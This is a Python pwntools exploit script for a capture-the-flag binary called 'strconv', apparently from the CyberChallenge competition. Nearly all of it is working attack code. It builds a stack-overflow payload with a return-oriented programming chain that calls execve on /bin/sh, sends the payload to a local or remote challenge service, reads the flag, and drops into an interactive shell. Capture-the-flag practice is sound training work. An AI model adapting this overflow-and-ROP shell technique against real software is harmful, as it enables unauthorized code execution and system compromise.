#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template strconv
from pwn import *
import struct

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'strconv')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("strconv.challs.cyberchallenge.it",37000)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No


payload = b'\x00' + b'A' * 263

binsh = 0x4b7204
# binsh = 0x68732f6e69622f
popRax = 0x450e67
popRdi = 0x40249f
popRsi = 0x000000000040a58e
popRdxRbx = 0x000000000049d4eb

syscall_gadget = 0x402254

# ROP Chain 
payload += p64(popRdi) + p64(binsh)
payload += p64(popRsi) + p64(0)
payload += p64(popRdxRbx) + p64(0) + p64(0)
payload += p64(popRax) + p64(0x3b)
payload += p64(syscall_gadget)



io = start()

print(io.recvuntil(b"> ").decode())

io.sendline(b"1")



print(io.recvuntil(b"Input : ").decode())

io.sendline(payload)

io.sendline(b"0")

io.sendline(b"cat ./flag")

print(io.recvline().decode())



io.interactive()



